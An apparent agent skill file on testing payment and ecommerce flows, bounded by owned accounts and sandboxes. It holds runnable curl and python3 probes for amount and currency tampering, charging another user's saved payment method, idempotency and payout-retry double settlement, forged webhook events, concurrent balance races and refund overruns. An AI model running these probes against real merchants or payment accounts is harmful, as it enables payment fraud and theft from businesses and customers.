---
name: payment-ecommerce
aliases: ["value-transfer-workflows"]
category: vulnerabilities
description: "Executable value-transfer procedure for payment and ecommerce rails: map the four representations of one transaction, then test amount and unit at each handoff, order and intent substitution, source binding, idempotency and payout retry, callback and fulfilment trust, reversal asymmetry and settlement races, with exact curl and python3 probes per test, validation, false positives, chain-to-impact, evidence bar, platform execution path and corpus basis."
depends_on: [business-logic, coupon-abuse, race-conditions, card-funding-logic, workflow-invariant-testing]
---

# Value transfer workflow attacks

Value transfer bugs live in the gaps between what the client displays, what the server records, what
the downstream processor confirms, and what fulfilment delivers. These are four representations of
one transaction, and every seam between them is a place where a number, an identity or a status can
diverge. The highest-value findings compose small primitives (a unit switch, a negative quantity, a
duplicated callback, an idempotency key that is not reused) into demonstrable value loss. A
hypothetical path rarely pays; a settled sandbox transaction at a manipulated amount does.

Deliverable: the rail map with the four representations named per step; the amount, unit and
identifier series for every probe with its control; the processor reference and the settled state that
proves the divergence; the named missing check (a re-derivation, a binding, a signature, a unique
constraint or an ordering guarantee); and the arithmetic of what an attacker gained. One settled order
at a wrong value is worth more than a page of theory.

## Ownership and boundaries

| Neighbor skill | Owns | Used here for |
|---|---|---|
| `business-logic` | class catalog, price and total integrity, workflow shortcuts, currency and rounding math, refund and credit arithmetic, signature canonicalisation | T1 and T2 borrow its boundary vocabulary; the impact ladder is its table |
| `coupon-abuse` | promotion engine, redemption rules, code inventory, stacking probes | T4 tests rail-side discount timing and reversal reissue only; the redemption engine belongs there |
| `race-conditions` | synchronisation, window widening, single-packet and last-byte technique | T6 supplies the payment invariant and the sequential control |
| `card-funding-logic` | funding-source switching, ledger states, negative balances, chargeback edges | T2 and T7 hand off source and ledger mechanics; this file owns the intent-to-capture handoff |
| `workflow-invariant-testing` | machine extraction, invariants, cheapest falsifier, evidence standard | the method behind T1 and every read-back |
| `idor`, `mass-assignment` | object authorization and server-owned fields | T2's source swap and T8's status fields |

One root cause, one finding: one missing re-derivation at capture is one finding even when two
surfaces price the order; a callback trust gap and an idempotency gap are separate findings with
separate fixes; the same settled order is not reported once per representation.

## Scope gate

1. Scope: `program_intel` with `action="scope"`, `platform` and `handle` confirms the storefront and
   payment host are in scope; `action="detail"` gives the summary. It returns no policy text, so the
   rules on sandbox testing, real charges, refunds and payouts are read from the program page and
   recorded first.
2. Identity: two researcher-owned test accounts through `obsidra_test_account` (`action="plan"` before
   `action="register"`; at most 2 per call, 8 per target, 60 s cooldown), one owned cart and order per
   account. Never a customer account, wallet, card, cart or order, even when the id is guessable.
3. Money: transactions run only in a program sandbox, test merchant or test instrument. With none,
   the finding is the missing control plus arithmetic on owned objects, never a real charge, refund
   or payout.
4. Callback and volume: use a processor sandbox or your own owned host for forged callbacks; never
   forge a live settlement event against a production merchant. Six requests per hypothesis, four
   concurrent at most in T6, no enumeration of ids or batch numbers, stop at the first proof.
5. State: record every order, intent, charge, refund and payout reference; cancel or reverse owned
   orders, say what could not be restored, and mask account, card and processor identifiers.

## Discovery signals

| Signal | Where to find it | Why it is vulnerable |
|---|---|---|
| `Hash`, `signature` or `checksum` in a payment POST | Checkout capture | HMAC over a concatenation without delimiters is smuggleable |
| `Idempotency-Key`, `ClientRequestId`, `requestId` | Request headers or body | Key scope, reuse or absence decides duplicate processing |
| `amount`, `price`, `total`, `currency`, `unit`, `locale` fields | Checkout capture, quote and capture steps | The server may trust a client amount, and a unit switch between steps changes the value by orders of magnitude |
| Redirect-based payment (hosted page, 3DS, wallet) | Redirect chain | Order or intent substitution between approval and capture |
| `wallet_id`, `payment_method_id`, `sourceMethodId` | Purchase request | Cross-user source binding is IDOR at the money |
| Callback paths (`/webhook`, `/callback`, `/notify`) | Bundle grep, endpoint list | An unsigned completion event triggers fulfilment |
| Client-controlled `order_id` at confirmation | Confirm request | Bind a cheap payment to an expensive order |
| Server-only fields in a campaign or order create | Response diff vs request | Mass assignment sets approval or status |
| `sender_batch_id` or a retry-generated key on payout | Payout flow | A fresh key on retry pays twice |

## Attack surface

Client trust: `amount`, `price`, `total`, `discount`, `tax`, `fee`, `unit`, `rate`, hidden fields,
loyalty and credit balances, rate, tax-jurisdiction and fee-schedule lookups, and multi-step values carried forward.

Server state: selection, checkout, authorize, capture, confirm, fulfil, refund and reverse. Each
transition is a race target; a balance check and its write are separate steps; a discount use count
incremented after order creation; inventory decremented between selection and confirm.

Downstream: processor intents and charges, callbacks, idempotency keys, client tokens, redirect URLs,
payout batches and settlement reports. Fulfilment: digital goods unlocked on a redirect versus a
server callback, reversal that does not revoke access, fulfil-then-charge ordering, and approval or
status fields the client can write.

## Mechanism table

| Mechanism | The assumption that breaks | Signal | Test |
|---|---|---|---|
| Price snapshot | The priced intent is re-derived or invalidated | Cart and intent disagree at finalization | T1, T2 |
| Unit or currency switch | One unit chain from quote to capture | The numeric amount survives a unit swap | T1 |
| Negative or zero amount | Sign and zero are rejected at every step | A credit in the debit direction | T1 |
| Source-method IDOR | The method belongs to the caller | Another user's wallet or method pays | T2 |
| Discount after quote | The discount is re-validated at capture | Applied after pricing, it survives settlement | T4 |
| Idempotency key scope | The key is scoped to principal and operation | A foreign or reused key short-circuits | T3 |
| Payout retry key | The same key survives every retry | A retry with a fresh batch id pays twice | T3 |
| Unsigned callback | The webhook signature is verified | A forged succeeded event fulfils | T5 |
| Weak callback verification | The signed byte string is the verified one | Raw versus parsed body differs | T5 |
| Check-then-write balance | The guard and the write are atomic | Parallel checkouts spend one balance | T6 |
| Reversal asymmetry | A reversal undoes fulfilment and charge | Reversed order keeps the goods | T7 |
| Partial refund overrun | Refunds are capped at the capture | Refund total exceeds the charge | T7 |
| Status mass assignment | Order status is server-owned | `status` or `admin_approval` written by the client | T8 |
| Channel parity | Every channel enforces the same guards | Mobile, GraphQL or partner API skips one | T8 |

## Decision tree

```
A flow moves value; you have one owned cart and one order.
- Map the four representations (displayed, intent, charge, fulfilment) -> T1.
- Vary the amount, unit, sign, precision at each step -> T1.
- Two orders at different values; substitute id at confirm or swap the source -> T2.
- Retry, reuse or cross-user idempotency key; payout retry path -> T3.
- Discount or fee applied after the quote, or repeated on accept -> T4.
- Callback path: unsigned, weakly signed, replayable, sandbox key -> T5.
- Balance, one-time grant or inventory under concurrency -> T6.
- Reverse after fulfilment; refund past capture; address or tax switch -> T7.
- Another channel or an older checkout with a weaker rule -> T8.
- Impact: settled value gained, repeatable, and which boundary -> chain table.
```

## Test 1: Map the rail, the four representations, amount and unit

Map one canonical flow and name the object that carries value at each step: what the client displays,
the priced intent, the charge (processor reference), and the fulfilment record. Then check whether any
pair may diverge. A price computed once when the page renders and never re-derived at finalization is
the most common original defect.

```python
#!/usr/bin/env python3
# Usage: python3 pay_amount.py https://shop.example.test <token> <owned-cart-id>
import json, sys, urllib.request, urllib.error
B, T, CART = sys.argv[1], sys.argv[2], sys.argv[3]
def post(path, payload):
    req = urllib.request.Request(B + path, data=json.dumps(payload).encode(), method="POST",
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + T})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(2000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(2000).decode("utf-8", "replace")
for path in ("/api/checkout/quote", "/api/checkout/intent"):
    st, body = post(path, {"cart_id": CART})
    print(path, st, body[:220])
CASES = [("control", 100), ("one-minor", 1), ("zero", 0), ("negative", -100),
         ("overflow", 2147483648), ("scientific", "1e10"), ("nan", "NaN"), ("infinity", "Infinity"),
         ("decimal", "0.001"), ("string", "100"), ("array", [100])]
for label, value in CASES:
    st, body = post("/api/checkout/quote", {"cart_id": CART, "amount": value, "unit": "USD"})
    print(f"{label:<10} quote status={st} body={body[:100]!r}")
for unit in ("USD", "JPY", "IDR", "VND", "KWD"):
    st, body = post("/api/checkout/quote", {"cart_id": CART, "amount": 10000, "unit": unit})
    print(f"unit={unit:<4} status={st} body={body[:120]!r}")
```

Distinguish the server behaviors: it ignores the price and recomputes (dead path), trusts it only on
first insert (tamper at add), recomputes before auth but not before capture (race the capture in T6),
or trusts it after a discount (apply then tamper). Decimal truncation compounds, and a
client-controlled divisor can round each part to zero. Currency and rounding math belong to
`business-logic`; the proof here is the settled minor-unit amount at the processor.

## Test 2: Order, intent and source substitution

Create two owned orders at different values, pay for the cheap one, then bind that payment to the
expensive order at confirm. The same identity seam moves money between users: replace the source
(`wallet_id`, `payment_method_id`, `sourceMethodId`) with another user's.

```bash
B='https://shop.example.test'; T='<token-A>'; TB='<token-B>'
CHEAP=$(curl -sS -X POST "$B/api/orders" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"sku":"<owned-sku>","qty":1}' | python3 -c 'import json,sys;print(json.load(sys.stdin)["order_id"])')
EXP=$(curl -sS -X POST "$B/api/orders" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"sku":"<owned-sku>","qty":10}' | python3 -c 'import json,sys;print(json.load(sys.stdin)["order_id"])')
INTENT=$(curl -sS -X POST "$B/api/pay/intent" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d "{\"order_id\":\"$CHEAP\"}" | python3 -c 'import json,sys;print(json.load(sys.stdin)["intent_id"])')
curl -sS -b /tmp/pay-cookies -c /tmp/pay-cookies -X POST "$B/api/pay/confirm" -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d "{\"intent_id\":\"$INTENT\",\"order_id\":\"$EXP\"}" -o /tmp/pay-sub.json -w 'substitute=%{http_code}\n'
SRC_B=$(curl -sS "$B/api/payment-methods" -H "Authorization: Bearer $TB" | python3 -c 'import json,sys;print(json.load(sys.stdin)[0]["id"])')
curl -sS -X POST "$B/api/checkout/pay" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d "{\"cart_id\":\"<owned-cart-A>\",\"payment_method_id\":\"$SRC_B\",\"saveMethod\":true}" -o /tmp/pay-src.json -w 'cross-source=%{http_code}\n'
curl -sS "$B/api/orders/$EXP" -H "Authorization: Bearer $T" | head -c 400; echo
```

Read both orders, the processor charge, and the source owner: a fulfilled expensive order with the
cheap charge, or a charge on B's source, is the finding. Variants: the return URL carries `order_id`;
a second order id is accepted on the same intent; `saveMethod` captures another user's credential; a
verified method is swapped for an unverified one; refunds bind to a cheap capture.

## Test 3: Idempotency, duplicate settlement and payout retry

An idempotency key exists so a retry does not double-process. It fails when the key is
client-generated and trusted, reused across operations, accepted from an attacker-supplied header, or
regenerated on a retry path. Payouts are the highest-value case: a timeout on the first call followed
by a retry with a fresh batch id pays twice.

```bash
B='https://shop.example.test'; TA='<token-A>'; TB='<token-B>'; KEY='<captured-idempotency-key>'
BODY='{"cart_id":"<owned-cart-A>","amount":100,"currency":"USD"}'
for i in 1 2; do
  curl -sS -o /tmp/pay-idem$i.json -w "same-key-$i=%{http_code}\n" -X POST "$B/api/checkout/confirm" \
    -H "Authorization: Bearer $TA" -H "Idempotency-Key: $KEY" -H 'Content-Type: application/json' -d "$BODY"
done
curl -sS -o /tmp/pay-idemB.json -w 'other-user=%{http_code}\n' -X POST "$B/api/checkout/confirm" \
  -H "Authorization: Bearer $TB" -H "Idempotency-Key: $KEY" -H 'Content-Type: application/json' -d "$BODY"
grep -o '"order_id"[^,]*' /tmp/pay-idem1.json /tmp/pay-idem2.json /tmp/pay-idemB.json 2>/dev/null | sort -u
# Payout: timeout the first call, retry, then read both settlements.
curl -sS -m 2 -X POST "$B/api/payouts" -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' -d '{"amount":100,"currency":"USD"}' -o /tmp/pay-p1.json -w 'payout1=%{http_code}\n'
curl -sS -X POST "$B/api/payouts" -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' -d '{"amount":100,"currency":"USD"}' -o /tmp/pay-p2.json -w 'payout2=%{http_code}\n'
```

The attacks: replay a success to inherit a completed status for a different operation; reuse a failed
attempt's key to grief future attempts; use another user's known key; force a timeout and retry with a
new `sender_batch_id`. Compare durable effects, not responses: two settlements, two payouts, or one
order completed without a charge. Look for `Idempotency-Key`, `X-Idempotency-Key`, `ClientRequestId`
and body fields; an echoed key is usually trusted.

## Test 4: Discount at the rail

The promotion engine belongs to `coupon-abuse`; this test covers how a discount meets the payment
rail: applied after the quote without re-pricing the intent, repeated on an accept endpoint with no
idempotency, and reissued when a reversal returns the code to unused.

```bash
B='https://shop.example.test'; T='<token-A>'; CART='<owned-cart-id>'
curl -sS -o /tmp/pay-q0.json -w 'quote=%{http_code}\n' -X POST "$B/api/checkout/quote" \
  -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d "{\"cart_id\":\"$CART\"}"
for i in 1 2 3; do
  curl -sS -o /tmp/pay-d$i.json -w "apply$i=%{http_code}\n" -X POST "$B/api/promo/apply" \
    -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"cart_id":"'"$CART"'","code":"<owned-or-test-code>","percentage":150}'
done
curl -sS -o /tmp/pay-i0.json -w 'intent=%{http_code}\n' -X POST "$B/api/checkout/intent" \
  -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d "{\"cart_id\":\"$CART\"}"
python3 - <<'PY'
import glob, json
for p in sorted(glob.glob('/tmp/pay-[qid]*.json')):
    try:
        d = json.load(open(p))
        print(p, {k: d.get(k) for k in ('total', 'discount', 'currency', 'intent_id') if k in d})
    except Exception as e:
        print(p, 'unreadable', e)
PY
```

Settle the order and compare the charge with the line-item arithmetic. Rail-side findings: a discount
that survives a cart mutation, a fee discount that repeats because the accept has no idempotency, a
client-sent percentage trusted server-side, or a reversal that reissues the code while the goods stay
delivered.

## Test 5: Callback and completion-event trust

Fulfilment is often driven by a downstream callback rather than the synchronous response. If the
application trusts a callback without verifying the signature, an attacker delivers a completed event
and unlocks goods or marks an order paid.

```bash
curl -sS -X POST 'https://shop.example.test/api/webhook' -H 'Content-Type: application/json' \
  -d '{"type":"payment.succeeded","data":{"object":{"metadata":{"order_id":"<owned-order-id>"},"amount":1,"currency":"USD"}}}' \
  -o /tmp/pay-cb.json -w 'forged=%{http_code}\n'
curl -sS 'https://shop.example.test/api/orders/<owned-order-id>' -H 'Authorization: Bearer <token-A>' | head -c 400; echo
# Replay a captured valid event after delivery, and try the raw-versus-parsed body trick.
curl -sS -X POST 'https://shop.example.test/api/webhook' -H 'Content-Type: application/json' \
  -H 'X-Signature: <captured-header>' --data-binary @/tmp/pay-captured-event.json -o /tmp/pay-cb2.json -w 'replay=%{http_code}\n'
python3 -c "
import json
raw = open('/tmp/pay-captured-event.json', 'rb').read()
parsed = json.dumps(json.loads(raw)).encode()
print('raw==reparsed', raw == parsed, 'raw_len', len(raw), 'parsed_len', len(parsed))
"
```

Read the order and entitlement after each call. Even with a signature, test a sandbox key leaked in a
bundle, a tolerance window that accepts old timestamps, verification over the parsed body while the
handler re-serializes, a content-type that reaches a different parser, and a second event injected
past the verifier. The signed field set matters: fields missing from the signed string, a
sandbox/live key mix-up, an endpoint that accepts both. When the verifier round-trips to a URL you
control, use `oob_create` and `oob_hits`. An unsigned event that moves an order from unpaid to paid
is the finding; a replayed valid event is a different one.

## Test 6: Race at the payment boundary

Payment invariants are the highest-value race targets: one balance, one one-time grant, one item of
stock. The mechanics (pair race, single-packet, last-byte, window widening) belong to
`race-conditions`; this test defines the invariant and the read-back.

```python
#!/usr/bin/env python3
# Two-phase race: N concurrent confirms against one owned one-time grant or balance.
# Usage: python3 pay_race.py https://shop.example.test <token> <owned-cart-id> <n>
import json, sys, threading, urllib.request, urllib.error
B, T, CART, N = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4])
results = []
def confirm():
    req = urllib.request.Request(B + "/api/checkout/confirm", method="POST",
        data=json.dumps({"cart_id": CART, "amount": 100, "currency": "USD"}).encode(),
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + T})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            results.append((r.status, r.read(300).decode("utf-8", "replace")))
    except urllib.error.HTTPError as e:
        results.append((e.code, e.read(300).decode("utf-8", "replace")))
threads = [threading.Thread(target=confirm) for _ in range(N)]
for t in threads: t.start()
for t in threads: t.join()
print("statuses:", sorted(s for s, _ in results))
```

Then read the authoritative state: the ledger, the redemption counter, the stock count and the number
of settled charges. A sequential control proves the limit works when serialized; if the parallel burst
passes with two settlements, the guard and the write are not atomic. Classic cases: double-spend a
credit balance, win a single-use discount, authorize all of the last stock then fail fulfilment after
charging, duplicate a capture through a retried callback. State the burst and the winners.

## Test 7: Reversal, refund and fulfilment asymmetry

Reversals and fulfilment are often processed asynchronously by different workers, so the state machine
can end in a combination the designers did not intend: charged and reversed, fulfilled and reversed,
or refunded twice.

```bash
B='https://shop.example.test'; T='<token-A>'; ORDER='<owned-order-id>'
curl -sS -o /tmp/pay-before.json "$B/api/orders/$ORDER" -H "Authorization: Bearer $T" -w 'before=%{http_code}\n'
curl -sS -X POST "$B/api/orders/$ORDER/reverse" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"reason":"test"}' -o /tmp/pay-rev.json -w 'reverse=%{http_code}\n'
curl -sS -o /tmp/pay-after.json "$B/api/orders/$ORDER" -H "Authorization: Bearer $T" -w 'after=%{http_code}\n'
curl -sS -o /tmp/pay-ent.json "$B/api/entitlements" -H "Authorization: Bearer $T" -w 'entitlements=%{http_code}\n'
curl -sS -X POST "$B/api/orders/$ORDER/refund" -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"amount":99999}' -o /tmp/pay-refund.json -w 'refund-over=%{http_code}\n'
python3 -c "
import json
for p in ('/tmp/pay-after.json','/tmp/pay-ent.json','/tmp/pay-refund.json'):
    try: print(p, json.dumps(json.load(open(p)))[:260])
    except Exception as e: print(p, 'unreadable', e)
"
```

Read the processor after each step. Finding shapes: the file or license stays accessible after the
reversal; a refund or reversal exceeds the capture; partial refunds each under a threshold sum above
the charge; the delivery address can be edited after payment; tax is computed on billing while
delivery crosses into a taxed jurisdiction; a return credits the buyer while the goods stay. Each is
a different missing check; keep the ledger and the entitlement read as one artifact.

## Test 8: Cross-channel parity and status fields

Every surface that moves value is a candidate weaker rule set: mobile and GraphQL twins, partner APIs,
the older checkout, the admin console, and a payout path settled by a batch job rather than the
checkout.

```bash
B='https://shop.example.test'; API='https://api.example.test'; T='<token-A>'
for base in "$B/api" "$API/v2" "$B/old/api" "$B/graphql"; do
  code=$(curl -sS -o /tmp/pay-ch.out -m 15 -w '%{http_code}' -X POST "$base/checkout/confirm" \
    -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
    -d '{"order_id":"<owned-order-id>","status":"PAID","admin_approval":"APPROVED"}')
  echo "$base status=$code body=$(head -c 120 /tmp/pay-ch.out)"
done
```

Ask one question per channel: does it re-derive the amount, re-check the owner, verify the callback and
limit the status fields? A mobile endpoint that accepts a client `status`, a GraphQL mutation that
skips promo revalidation, or a partner API with a looser source check is the same invariant behind a
different door.

## Payment flow bypass matrix

| Flow step | Bypass | Technique | Impact |
|---|---|---|---|
| Price calculation | Client-supplied price trusted | Modify `price` or `amount` in the checkout POST | Purchase at arbitrary value |
| Currency selection | Unit swap between steps | Change `currency` between quote and capture | Pay a fraction of the price |
| Payment confirmation | Order-id substitution | Pay a cheap order, confirm against an expensive one | Cheap payment for expensive goods |
| Signature validation | HMAC concatenation smuggling | Embed a value in a controllable field, re-split the canonical string | Signature valid, amount changed |
| Payout settlement | Double payout via retry | Timeout the first call, retry with a fresh batch id | Two settlements for one payout |

## Provider quirks

| Provider shape | Quirk | Exploitation | Impact |
|---|---|---|---|
| Fee-discount offers without idempotency | The accept endpoint has no unique constraint | Sequential repetition of accept | Unlimited fee-free processing |
| Caller-generated payout batch id | A fresh batch id on retry is a new payout | Timeout the first call, retry, both settle | Double payout |
| Redirect flow exposing an order id | The order id appears in the client URL | Swap it between approval and capture | Pay cheap, fulfil expensive |
| HMAC over concatenated names and values | No delimiters in the canonical string | A controllable field smuggles another value | Arbitrary amount manipulation |
| Client-side payment nonce | The nonce is generated in the client | Replay a sandbox nonce against production | Bypass method verification |

## Defense-bypass pairs

| Defense | Bypass | Corpus evidence |
|---|---|---|
| HMAC signature on a payment request | Concatenation without delimiters, smuggled through a controllable field | `synack-057`, `vendor-002` |
| Server recomputes price before capture | Modify the amount at authorize, not at create; race the capture before the recompute | `synack-045` |
| Callback signature verification | Sandbox key in a bundle; tolerance window; raw-versus-parsed body difference | `synack-052`, `given-004` |
| Amount validation at confirmation | Two orders: pay small, bind the payment to the large order | `synack-045`, `vendor-030` |
| Session-bound source selection | IDOR on the source id when the consumer is checked but the funding source is not | `vendor-030` |
| Admin-only approval status | Mass assignment with the full object and the approval field set | `synack-036` |
| Idempotency on payouts | The retry path generates a new key | `vendor-013`, `synack-067` |

## Validation

1. The rail map: the four representations per step, with the exact field names and the object that
   carries value.
2. The request series: every probe with its control, the status, the settled processor reference and
   the server read-back after the series.
3. The divergence: a settled charge at a manipulated amount, a fulfilled order bound to a cheap
   payment, a second settlement or payout, a duplicated grant, or a retained entitlement after a
   reversal.
4. The arithmetic: value per event times the events actually demonstrated, capped by what you own and
   the program's rules; no theoretical volume.
5. The named missing check and the surface that skips it: re-derivation, binding, signature, unique
   constraint, ordering guarantee or atomic guard.
6. A cold-state reproduction and a restore statement for every owned order, charge, refund and
   payout; all identifiers masked in the report body.

## False positives

- The UI shows a modified value but the server recomputes silently before capture: the control works.
- A sandbox-only defect with a production fix deployed: report production behavior, not the sandbox's.
- A bug gated by trusted-partner authentication and unreachable from a normal user: not exploitable.
- A race that triggers a transaction rollback instead of a double charge: correct handling.
- A callback endpoint that accepts unsigned events only in a dev environment with a hostname gate.
- A discount or fee that the program's published rules legitimately allow.
- A negative amount rejected at capture but accepted at quote: the finding is the one that settles.

## Chain to impact

| Chain | Steps | Impact shape |
|---|---|---|
| Unit swap plus discount plus reversal | Checkout in a low-value unit, apply a discount, reverse at the original unit | Net positive: paid a fraction, reversed at full value |
| Idempotency reuse plus race | One successful small operation; race large ones with the same key | Settled value without processing |
| Callback forge plus discount reissue | Forge a succeeded event, trigger a reversal, the code returns to unused | Free goods plus recycled discount |
| Two-order substitution plus intent reuse | Pay cheap via the hosted page; swap the order id at confirm | Expensive order fulfilled for a cheap charge |
| Race plus balance double-spend | Parallel checkouts each read the pre-debit balance and commit | Double-spend of one balance |
| TOCTOU provisioning plus permanent ownership | Race the publish during processing; the paid flag never stamps | Paid asset owned for free |
| Duplicate settlement plus payout retry | Force a timeout, retry with a fresh batch id, both settle | Two payouts for one obligation |

## Evidence bar

- The rail map with the four representations, endpoint and field names, and the processor object
  (intent, charge, refund, payout) per step.
- The request chain: exact requests with headers and body, the control, and the status of each.
- The settled proof: the processor reference for the manipulated amount, the order and fulfilment
  records read after the series, the second settlement or payout id, or the retained entitlement.
- The arithmetic and the cap: value per event, events demonstrated, owned-object limit; the named
  missing check and the surface that should have enforced it.
- The restore statement and the masked identifiers; sandbox or test-mode proof where real money is
  involved.
- A second read from a different surface that agrees (order page, ledger, entitlement page), so the
  finding is not a single-endpoint illusion.

Rejected: a modified response with no settled state; a quote that disagrees with the cart but never
captures; a forged callback with no fulfilment change; a race claim with no sequential control; a
refund claim with no ledger; an idempotency claim with no second durable effect; a payout claim
without two processor references; a unit claim without the settled minor-unit amount.

## Platform execution path

1. `chain-building` with `vulnclass="payment-abuse"` for the chain skeleton and proof bar; use
   `"business-logic"`, `"coupon-abuse"` or `"race-condition"` when the round targets the rail-side
   primitive rather than settlement.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the storefront and
   payment host are in scope; `action="detail"` for the summary. It returns no policy text, so the
   rules on sandbox transactions, refunds and payouts are read from the program page first.
3. `obsidra_test_account` with `action="plan"` and `host` before registration; `action="register"`
   with `max_accounts=2`; `action="list"` for ids; `action="email_check"` with `subject_contains` or
   `link_regex` for verification mails; `action="reveal"` with `reveal=true` only when a login needs
   the credential; `action="delete"` at engagement end.
4. `traffic_search` with `host`, `contains` for value paths (`checkout`, `pay`, `confirm`, `intent`,
   `refund`, `reverse`, `payout`, `webhook`) and `body_contains` for fields (`amount`, `currency`,
   `order_id`, `intent_id`, `idempotency`, `signature`, `wallet`), `limit` at most 10 and `page` to
   continue; `traffic_get` with the row `id`; `traffic_blob` with the `hash` when a large body was
   truncated.
5. `oob_create` with a `purpose` naming the source and a short `ttl_minutes` for a blind verifier or
   a callback round-trip to a URL you control; read `configured` first, embed `url` or
   `token.host_hint`, then `oob_hits` with `token`, `after_id` and `wait_seconds` (120 is the cap).
   A payment flow usually proves itself in band; OOB is for the verifier that fetches.
6. `record_fact` once per verdict: `summary` the conclusion, `detail` the rail map and the series,
   `evidence` the settled reference or the read-back line, `confidence` `observed` or `inferred`,
   `facts[]` for a batch. A negative result is a fact too and stops the direction.
7. `report_finding` with `vulnclass="payment-abuse"` (or the primitive class when the rail is only
   the transport), a `name` that is a title within 96 characters, `severity`, `summary`, `evidence`,
   `description` (root cause), `impact` (settled value, whose value, demonstrated frequency),
   `remediation`, `asset_ids`, `intent_id` and `traffic_refs` with roles `baseline`, `proof`,
   `verification`, `supporting`.
8. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`; then
   `get_finding_traffic` and `update_finding_report` with the version read; `list_findings` first to
   attach to the existing record.
9. `honeypot_check` before a retry or race loop; `add_task_hint` to hand a chain step to another
   task; `prove_goal` or `goal_met` only when the settled divergence or the authoritative state
   change is reached.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-045` | The price is computed once when the page renders and never re-derived at finalization, so intent and live cart can disagree. T1 and T2. |
| `synack-003` | A client-controlled divisor with per-part rounding: raise the installment count and each part rounds to zero, so the parts do not sum. T1. |
| `synack-067` | Balance validation and mutation are separate steps; each request is valid alone and the sequence is not. T6's invariant and control. |
| `vendor-022` | Validation and update in separate statements under a weak isolation level: concurrent requests read the same pre-state and all commit. T6 and T3. |
| `vendor-030` | A random id used as the only authorization becomes a bearer token; ids leak and new routes forget the check. T2. |
| `vendor-013` | An authorization predicate reads a stale shadow copy instead of the source of truth. T3's cached paid status and T6's stale balance read. |
| `given-004` | A validator must handle a value before deciding, so a rejection can still be a side effect. T5's forged callback and T7's "rejected" reversal that still moves state. |
| `synack-052` | The server returns a workflow verdict to the client and never records it in session state, so response tampering advances the flow. T7's fulfilment gate and T8's status field. |
| `synack-057` | A parser/validator differential in a structured field: the validator checked structure and never inspected the sub-syntax. T5. |
| `given-001` | Deprecation is documentation, reachability is routing; the old endpoint keeps answering the old way. T8's older checkout. |

## Framing and triager pushback

What makes it payable: a demonstrable value loss in a test environment or a documented production
path; a quantifiable multiplier (unit switch, repeated discount, double settlement); the full request
chain from a cold state to a completed operation; and the processor reference showing the manipulated
amount or duplicate settlement was actually accepted.

Common pushback and the answer:
- "Fraud detection would catch it." Fraud detection is a compensating control, not a fix; show the
  logic-level divergence and that one test transaction is not a pattern.
- "Our callback is signed." Show the missing verification, the exposed key, the tolerance window or
  the raw-versus-parsed body difference, with the accepted event.
- "Negative quantity is caught." Test decimals, string-versus-number, array-as-quantity, unit
  variants and the step the check does not cover.
- "You need a valid source method." Use test-mode credentials and show the server-side mishandling.
- "Requires admin." Discounts and payouts may; negative quantity and unit switches usually do not.

Preempt: use sandbox processors, never a credential you do not own, state the demonstrated value, and attach the request chain with statuses plus sandbox dashboard captures. Keep physical
fulfilment out of the proof when a digital flow can carry it.

## Failure modes and when not to use

- The flow is a single-step hosted checkout where the processor computes and displays the amount; the
  application never sees a re-derivable amount, so this class is the processor's, not the app's.
- The program forbids financial actions or real charges; stay with owned objects and the missing
  control, and say the settlement was not demonstrated.
- The server recomputes from immutable line items at capture and the callback is signed and deduped;
  the rail is hardened, and the remaining surfaces are the channel and status fields.
- The order is created by a trusted back office with no client path; there is no client-trust
  boundary to cross. A quote that disagrees with the cart is supporting evidence, not a finding,
  until a settle or a fulfilment follows.
- The retry path is deduplicated by the processor, not the app; cite the processor reference and do
  not claim double payment from two accepted requests.

## Pro tips

1. Processor sandboxes show the exact value the server requested; that is the ground truth.
2. Unit confusion is the highest-value, lowest-effort bug in the class. Check every endpoint that
   takes a currency, unit or locale between quote and capture.
3. Decimal truncation compounds; frame the impact with the demonstrated rate and the cap.
4. Callback bugs are findable by grepping the bundle for `callback`, `webhook` and `notify`, then
   comparing the verifier's byte string with the handler's parse.
5. When a race succeeds, quantify the burst and the winners; a small burst with two winners is a
   different impact claim from a large one with ten.
6. Test simple sequential repetition before a race: many duplicate-processing bugs need no
   concurrency at all.
7. For any HMAC-signed payment request, find the canonicalization. If it concatenates values without
   delimiters, every controllable field (email, description, name) is a smuggling vector.
8. Verify the same idempotency key survives every retry path; a fresh key on retry is a duplicate
   settlement.
9. Every field the UI hides but the API accepts is a mass-assignment candidate; diff the response
    after a server-side state change and try writing each new field.
10. Keep the read-back separate from the write response: order page, ledger and entitlement page must
    agree before the finding is real. One root cause, one finding: do not report the same missing
    re-derivation once per endpoint.

## Summary

Value transfer bugs live in the trust gaps between client display, server record, processor
confirmation and fulfilment. The durable payable classes are unit and amount divergence, order and
intent substitution, cross-user source binding, duplicate settlement through idempotency or payout
retry, weakly verified callbacks, reversal without revocation, and races on balances and one-time grants; the downstream exposure is dispute and chargeback liability plus incorrect tax reporting. Prove the bug with a settled sandbox transaction or a processor reference at the manipulated
value, read the authoritative state after the series, name the missing check, and express impact in
concrete value terms. The class catalog belongs to `business-logic`, the promotion engine to
`coupon-abuse`, the race mechanics to `race-conditions`, the ledger to `card-funding-logic`, and the
machine method to `workflow-invariant-testing`; this file owns the rail and the four representations.
